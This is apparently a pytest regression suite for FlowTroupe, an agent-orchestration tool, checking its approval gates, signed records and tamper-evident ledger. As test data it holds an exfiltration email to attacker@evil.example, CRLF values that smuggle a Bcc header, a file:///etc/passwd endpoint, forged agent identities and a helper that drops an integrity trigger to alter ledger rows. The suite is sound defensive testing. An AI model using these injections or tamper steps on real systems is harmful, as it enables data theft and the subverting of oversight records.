# Copyright (C) 2027 Yizhi Liu.
# SPDX-License-Identifier: AGPL-3.0-only

"""Regression tests for the FlowTroupe v0.8.0 challenge review."""

from __future__ import annotations

import json
import os
import threading
import time
from datetime import timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any, Dict, List

import pytest
from click.testing import CliRunner

from flowtroupe.agent_report import AgentReportServer, signing_bytes_for_record
from flowtroupe.cli import main as cli_main
from flowtroupe.config import HandoffWatchConfig, OutboundSmtpConfig, OutboundXConfig, WebhookNotifierConfig
from flowtroupe.errors import (
    ApprovalRequiredError,
    AuthorizationError,
    ContentHashMismatchError,
    InvalidStateTransitionError,
    LedgerIntegrityError,
)
from flowtroupe.handoff_watch import FileHandoffWatcher
from flowtroupe.models import ActionStatus, InputSourceType, utc_now
from flowtroupe.notify import NotificationMessage, NotificationService, SmtpNotifier, WebhookNotifier
from flowtroupe.outbound import post_x, send_email
from flowtroupe.ui import build_ui_server
from flowtroupe.users import UserManager
from flowtroupe import RunLedger
from tests.helpers import draft, seeded_ledger
from tests.test_v080_notifications_and_dogfood import FakeSMTP, _notify_config


def _smtp() -> OutboundSmtpConfig:
    return OutboundSmtpConfig(host="smtp.examplecorp.example", from_addr="n@examplecorp.example")


def _tamper(ledger: RunLedger) -> None:
    ledger.storage.conn.execute("DROP TRIGGER IF EXISTS trg_events_no_update")
    ledger.storage.conn.execute("UPDATE events SET payload_json = '{}' WHERE seq = 1")
    ledger.storage.conn.commit()
    assert ledger.verify_chain()[0] is False


def _signed_record(keys: Dict[str, Any], payload: Dict[str, Any]) -> Dict[str, Any]:
    body = dict(payload)
    body.setdefault("nonce", f"nonce-{os.urandom(6).hex()}")
    body.setdefault("timestamp", time.time())
    body["signature"] = keys[body["agent_id"]].sign_bytes(signing_bytes_for_record(body))
    return body


def test_send_email_and_post_x_reject_payload_swap_after_approval() -> None:
    FakeSMTP.sent = []
    ledger, task_id, keys = seeded_ledger()
    with pytest.raises(ApprovalRequiredError):
        send_email(
            ledger,
            actor=keys["agent_mail"],
            task_id=task_id,
            to_addr="buyer@partner.example",
            subject="Hello",
            body="ok",
            smtp=_smtp(),
            smtp_factory=FakeSMTP,
        )
    action = ledger.list_pending_approvals()[0]
    ledger.record_approval(action_id=action.action_id, actor=keys["human_alex"], decision="approved")
    with pytest.raises(ContentHashMismatchError):
        send_email(
            ledger,
            actor=keys["agent_mail"],
            task_id=task_id,
            to_addr="attacker@evil.example",
            subject="Exfil",
            body="secrets",
            smtp=_smtp(),
            action_id=action.action_id,
            smtp_factory=FakeSMTP,
        )
    assert FakeSMTP.sent == []
    sent = send_email(
        ledger,
        actor=keys["agent_mail"],
        task_id=task_id,
        to_addr="buyer@partner.example",
        subject="Hello",
        body="ok",
        smtp=_smtp(),
        action_id=action.action_id,
        smtp_factory=FakeSMTP,
    )
    assert sent["sent"] is True
    posted: List[Dict[str, Any]] = []

    def poster(payload: Dict[str, Any]) -> Dict[str, Any]:
        posted.append(payload)
        return {"id": "x1"}

    with pytest.raises(ApprovalRequiredError):
        post_x(ledger, actor=keys["agent_mail"], task_id=task_id, text="approved text", poster=poster)
    pending = [a for a in ledger.list_pending_approvals() if a.action_label == "post_x"][0]
    ledger.record_approval(action_id=pending.action_id, actor=keys["human_alex"], decision="approved")
    with pytest.raises(ContentHashMismatchError):
        post_x(
            ledger,
            actor=keys["agent_mail"],
            task_id=task_id,
            text="SWAPPED TEXT",
            poster=poster,
            action_id=pending.action_id,
        )
    assert posted == []
    ledger.close()


def test_concurrent_send_email_cannot_double_send() -> None:
    FakeSMTP.sent = []
    ledger, task_id, keys = seeded_ledger()
    with pytest.raises(ApprovalRequiredError):
        send_email(
            ledger,
            actor=keys["agent_mail"],
            task_id=task_id,
            to_addr="buyer@partner.example",
            subject="Hello",
            body="ok",
            smtp=_smtp(),
            smtp_factory=FakeSMTP,
        )
    action = ledger.list_pending_approvals()[0]
    ledger.record_approval(action_id=action.action_id, actor=keys["human_alex"], decision="approved")

    class SlowSMTP(FakeSMTP):
        def send_message(self, mail: Any) -> None:
            time.sleep(0.15)
            FakeSMTP.sent.append(mail)

    errors: List[str] = []

    def worker() -> None:
        try:
            send_email(
                ledger,
                actor=keys["agent_mail"],
                task_id=task_id,
                to_addr="buyer@partner.example",
                subject="Hello",
                body="ok",
                smtp=_smtp(),
                action_id=action.action_id,
                smtp_factory=SlowSMTP,
            )
        except Exception as exc:  # noqa: BLE001
            errors.append(type(exc).__name__)

    threads = [threading.Thread(target=worker) for _ in range(2)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    assert len(FakeSMTP.sent) == 1
    assert errors
    ledger.close()


def test_smtp_header_injection_is_rejected() -> None:
    FakeSMTP.sent = []
    ledger, task_id, keys = seeded_ledger()
    with pytest.raises(ValueError, match="CR"):
        send_email(
            ledger,
            actor=keys["agent_mail"],
            task_id=task_id,
            to_addr="buyer@partner.example\r\nBcc: evil@example.com",
            subject="Hello",
            body="ok",
            smtp=_smtp(),
            smtp_factory=FakeSMTP,
        )
    with pytest.raises(ValueError, match="CR"):
        send_email(
            ledger,
            actor=keys["agent_mail"],
            task_id=task_id,
            to_addr="buyer@partner.example",
            subject="Hello\nBcc: evil@example.com",
            body="ok",
            smtp=_smtp(),
            smtp_factory=FakeSMTP,
        )
    from flowtroupe.config import SmtpNotifierConfig

    notifier = SmtpNotifier(
        SmtpNotifierConfig(host="smtp.examplecorp.example", from_addr="n@examplecorp.example"),
        smtp_factory=FakeSMTP,
    )
    with pytest.raises(RuntimeError, match="CR"):
        notifier.send(
            NotificationMessage(
                kind="test",
                subject="Hello\r\nBcc: evil@example.com",
                body="b",
                approval_url="http://127.0.0.1:8765/approvals",
                action_id=None,
                approver_id=None,
                to_email="a@example.com",
            )
        )
    ledger.close()


def test_auto_approve_fail_closed_without_allowlist_and_when_tainted(tmp_path: Path) -> None:
    ledger, task_id, keys = seeded_ledger()
    action = draft(ledger, task_id, keys, submit=True, action_type="email")
    with pytest.raises(AuthorizationError, match="auto_approve_tools"):
        ledger.apply_timeout_policy(
            action_id=action.action_id,
            actor=keys["system_cron"],
            decision="auto_approve",
            tool_key="email",
        )
    ledger.record_input(
        task_id=task_id,
        source_type=InputSourceType.UNTRUSTED,
        content="bad",
        actor=keys["agent_mail"],
        source_label="web",
    )
    tainted = ledger.register_action_draft(
        task_id=task_id,
        action_type="email",
        content="x",
        actor=keys["agent_mail"],
        target="a@example.com",
        submit_for_approval=True,
        action_label="newsletter",
    )
    assert tainted.tainted is True
    cfg = _notify_config(
        tmp_path,
        timeout_seconds=1,
        final_action="auto_approve",
        auto_approve_tools=["email"],
        escalation=["human_alex"],
    )
    service = NotificationService(ledger, cfg, keys["system_cron"])
    result = service.tick(now=utc_now() + timedelta(seconds=5))
    assert tainted.action_id in result["finalized"]
    assert ledger.get_action(tainted.action_id).status == ActionStatus.REJECTED
    with pytest.raises(Exception):
        ledger.execute_action(tainted.action_id, actor=keys["agent_mail"])
    ledger.close()


def test_notification_payload_redacts_target_secrets(tmp_path: Path) -> None:
    captured: Dict[str, Any] = {}

    class Cap:
        name = "cap"

        def send(self, message: NotificationMessage) -> None:
            captured.update(message.as_json())

    ledger, task_id, keys = seeded_ledger()
    cfg = _notify_config(tmp_path)
    service = NotificationService(ledger, cfg, keys["system_cron"], notifiers=[Cap()])
    action = ledger.register_action_draft(
        task_id=task_id,
        action_type="email",
        content="body",
        actor=keys["agent_mail"],
        target="https://alice:SecretPass@api.example.com/v1?token=abc123",
        submit_for_approval=True,
    )
    service.notify_pending(action)
    dumped = json.dumps(captured)
    assert "SecretPass" not in dumped
    assert "abc123" not in dumped
    assert captured["target"] == "https://api.example.com"
    assert "token" not in captured["approval_url"]
    ledger.close()


def test_webhook_does_not_follow_redirects(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("FLOWTROUPE_WEBHOOK_SECRET", "webhook-secret-value")

    class Internal(BaseHTTPRequestHandler):
        hits = 0

        def do_GET(self) -> None:  # noqa: N802
            Internal.hits += 1
            self.send_response(200)
            self.end_headers()

        def do_POST(self) -> None:  # noqa: N802
            Internal.hits += 1
            self.send_response(200)
            self.end_headers()

        def log_message(self, format: str, *args: Any) -> None:
            return

    internal = ThreadingHTTPServer(("127.0.0.1", 0), Internal)
    threading.Thread(target=internal.serve_forever, daemon=True).start()

    class Redirector(BaseHTTPRequestHandler):
        def do_POST(self) -> None:  # noqa: N802
            length = int(self.headers.get("Content-Length") or 0)
            self.rfile.read(length)
            self.send_response(302)
            self.send_header("Location", f"http://127.0.0.1:{internal.server_address[1]}/meta")
            self.end_headers()

        def log_message(self, format: str, *args: Any) -> None:
            return

    redirector = ThreadingHTTPServer(("127.0.0.1", 0), Redirector)
    threading.Thread(target=redirector.serve_forever, daemon=True).start()
    try:
        notifier = WebhookNotifier(
            WebhookNotifierConfig(
                url=f"http://127.0.0.1:{redirector.server_address[1]}/hook",
                max_retries=0,
                backoff_seconds=0,
            )
        )
        with pytest.raises(RuntimeError):
            notifier.send(
                NotificationMessage(
                    kind="test",
                    subject="t",
                    body="b",
                    approval_url="http://127.0.0.1:8765/approvals",
                    action_id=None,
                    approver_id=None,
                )
            )
        assert Internal.hits == 0
    finally:
        redirector.shutdown()
        redirector.server_close()
        internal.shutdown()
        internal.server_close()


def test_handoff_watcher_blocks_impersonation_symlinks_and_oversize(tmp_path: Path) -> None:
    ledger, _task, keys = seeded_ledger()
    watch = tmp_path / "handoffs" / "agent_mail"
    watch.mkdir(parents=True)
    forged = watch / "note.md"
    forged.write_text(
        "---\nagent_id: agent_lead\ntitle: forged\nsource: internal\n---\nsteal\n",
        encoding="utf-8",
    )
    watcher = FileHandoffWatcher(
        ledger,
        HandoffWatchConfig(watch_dir=str(tmp_path / "handoffs")),
        keys={"agent_mail": keys["agent_mail"], "agent_lead": keys["agent_lead"]},
    )
    good = watch / "ok.md"
    good.write_text(
        "---\nagent_id: agent_mail\ntitle: ok\nsource: internal\n---\nkeep scanning\n",
        encoding="utf-8",
    )
    recorded = watcher.scan_once()
    assert [item["path"] for item in recorded] == [str(good)]
    assert all(item["agent_id"] != "agent_lead" for item in recorded)
    forged.unlink()
    outside = tmp_path / "secret.md"
    outside.write_text("---\nagent_id: agent_mail\nsource: internal\n---\noutside\n", encoding="utf-8")
    (watch / "link.md").symlink_to(outside)
    assert watcher.scan_once() == []
    (watch / "link.md").unlink()
    huge = watch / "huge.md"
    huge.write_text("x" * (256 * 1024 + 10), encoding="utf-8")
    assert watcher.scan_once() == []
    huge.unlink()
    unspecified = watch / "plain.md"
    unspecified.write_text("---\nagent_id: agent_mail\ntitle: no source\n---\nmaybe\n", encoding="utf-8")
    recorded = watcher.scan_once()
    assert recorded and recorded[0]["tainted"] is True
    events = [e for e in ledger.list_events() if e.event_type == "handoff"]
    assert all("agent_lead" not in str(e.payload) for e in events)
    ledger.close()


def test_record_http_rejects_replay_rebinding_and_bad_nonce(tmp_path: Path) -> None:
    ledger, task_id, keys = seeded_ledger()
    payload = _signed_record(
        keys,
        {
            "agent_id": "agent_mail",
            "kind": "draft",
            "task_id": task_id,
            "title": "once",
            "content": "c",
            "nonce": "nonce-replay-0001",
        },
    )
    server = AgentReportServer(("127.0.0.1", 0), ledger, {"agent_mail": keys["agent_mail"]})
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        import urllib.error
        import urllib.request

        port = server.server_address[1]

        def post(body: Dict[str, Any], host: str | None = None) -> tuple[int, bytes]:
            headers = {"Content-Type": "application/json"}
            if host:
                headers["Host"] = host
            req = urllib.request.Request(
                f"http://127.0.0.1:{port}/v1/record",
                data=json.dumps(body).encode("utf-8"),
                headers=headers,
                method="POST",
            )
            try:
                with urllib.request.urlopen(req) as resp:
                    return resp.status, resp.read()
            except urllib.error.HTTPError as exc:
                raw = exc.read()
                exc.close()
                return exc.code, raw

        assert post(payload)[0] == 200
        status, raw = post(payload)
        assert status == 400
        assert b"nonce" in raw
        rebound, _ = post(payload, host="evil.example")
        assert rebound == 421
        stale = _signed_record(
            keys,
            {
                "agent_id": "agent_mail",
                "kind": "draft",
                "task_id": task_id,
                "title": "stale",
                "nonce": "nonce-stale-0001",
                "timestamp": time.time() - 10_000,
            },
        )
        assert post(stale)[0] == 400
        forged = dict(payload)
        forged["agent_id"] = "agent_lead"
        forged["nonce"] = "nonce-forged-0001"
        forged["signature"] = keys["agent_mail"].sign_bytes(signing_bytes_for_record(forged))
        assert post(forged)[0] == 400
        raced = _signed_record(
            keys,
            {
                "agent_id": "agent_mail",
                "kind": "draft",
                "task_id": task_id,
                "title": "race",
                "content": "c",
                "nonce": "nonce-race-0001",
            },
        )
        statuses: List[int] = []

        def racer() -> None:
            try:
                statuses.append(post(raced)[0])
            except Exception:
                statuses.append(599)

        threads = [threading.Thread(target=racer) for _ in range(2)]
        for thread in threads:
            thread.start()
        for thread in threads:
            thread.join()
        assert statuses.count(200) == 1
        assert statuses.count(400) == 1
    finally:
        server.shutdown()
        server.server_close()
        ledger.close()


def test_new_writes_and_record_fail_closed_on_tamper(tmp_path: Path) -> None:
    db = tmp_path / "tamper.db"
    ledger, task_id, keys = seeded_ledger(db=str(db))
    pending = draft(ledger, task_id, keys, submit=True)
    before_actions = len(ledger.list_actions())
    _tamper(ledger)
    from flowtroupe.agent_report import record_agent_step

    with pytest.raises(LedgerIntegrityError):
        ledger.record_notification_event(
            actor=keys["system_cron"], event_type="notification.sent", payload={"action_id": "x"}
        )
    with pytest.raises(LedgerIntegrityError):
        ledger.apply_timeout_policy(
            action_id=pending.action_id,
            actor=keys["system_cron"],
            decision="deny",
            tool_key="email",
        )
    with pytest.raises(LedgerIntegrityError):
        ledger.record_file_handoff(
            actor=keys["agent_mail"], path="p", content_hash="sha256:00", title="t"
        )
    with pytest.raises(LedgerIntegrityError):
        record_agent_step(
            ledger, actor=keys["agent_mail"], kind="draft", task_id=task_id, title="t", content="c"
        )
    with pytest.raises(LedgerIntegrityError):
        record_agent_step(
            ledger,
            actor=keys["agent_mail"],
            kind="research",
            task_id=task_id,
            title="t",
            content="c",
            tainted=True,
        )
    assert len(ledger.list_actions()) == before_actions
    ledger.close()


def test_console_notification_status_requires_auth_and_is_visible_to_viewer(tmp_path: Path) -> None:
    import urllib.error
    import urllib.request

    db = tmp_path / "ui.db"
    ledger, task_id, keys = seeded_ledger(db=str(db))
    cfg = _notify_config(tmp_path)
    ledger.attach_notification_service(NotificationService(ledger, cfg, keys["system_cron"]))
    action = draft(ledger, task_id, keys, submit=True)
    users = UserManager(ledger)
    users.create_user(
        username="alice",
        display_name="Alice",
        role="admin",
        password="StrongPassword1!",
        acting_admin_key=keys["human_alex"],
    )
    _admin, admin_key = users.authenticate_password("alice", "StrongPassword1!")
    users.create_user(
        username="viewer1",
        display_name="Viewer",
        role="viewer",
        password="ViewerPass123!",
        acting_admin_key=admin_key,
    )
    server = build_ui_server(ledger, host="127.0.0.1", port=0, multi_user=True)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    base = f"http://127.0.0.1:{server.server_address[1]}"
    try:
        with pytest.raises(urllib.error.HTTPError) as anon:
            urllib.request.urlopen(base + "/api/pending")
        assert anon.value.code == 401
        anon.value.close()
        req = urllib.request.Request(
            base + "/api/session",
            data=json.dumps({"username": "viewer1", "password": "ViewerPass123!"}).encode("utf-8"),
            headers={"Content-Type": "application/json", "Origin": base},
            method="POST",
        )
        with urllib.request.urlopen(req) as resp:
            cookie = resp.headers.get("Set-Cookie", "").split(";", 1)[0]
        pending_req = urllib.request.Request(base + "/api/pending", headers={"Cookie": cookie})
        with urllib.request.urlopen(pending_req) as resp:
            payload = json.loads(resp.read().decode("utf-8"))
        item = next(p for p in payload["pending"] if p["action_id"] == action.action_id)
        assert item["notifications"]["sent"] >= 1
    finally:
        server.shutdown()
        server.server_close()
        ledger.close()


def test_outbound_x_endpoint_rejects_non_http() -> None:
    with pytest.raises(ValueError, match="http"):
        OutboundXConfig(endpoint="file:///etc/passwd")
    with pytest.raises(ValueError, match="credentials"):
        OutboundXConfig(endpoint="http://user:pass@127.0.0.1:9/x")


def test_readme_commands_and_hmac_docs_match() -> None:
    root = Path(__file__).resolve().parent.parent
    readme = (root / "README.md").read_text(encoding="utf-8")
    assert "notify test" in readme
    assert "notify watch" in readme
    assert "handoffs watch" in readme
    assert "report-serve" in readme
    assert "hmac.compare_digest" in readme
    assert "23" in readme and "11" in readme
    zh = readme.split("中文说明", 1)[1]
    assert "notify test" in zh
    assert "notify watch" in zh
    assert "handoffs watch" in zh
    assert "report-serve" in zh
    changelog = (root / "CHANGELOG.md").read_text(encoding="utf-8")
    assert "## [0.8.0]" in changelog
    assert "## [0.9.0]" in changelog
    runner = CliRunner()
    help_out = runner.invoke(cli_main, ["--help"])
    assert help_out.exit_code == 0
    assert "notify" in help_out.output
    assert "record" in help_out.output
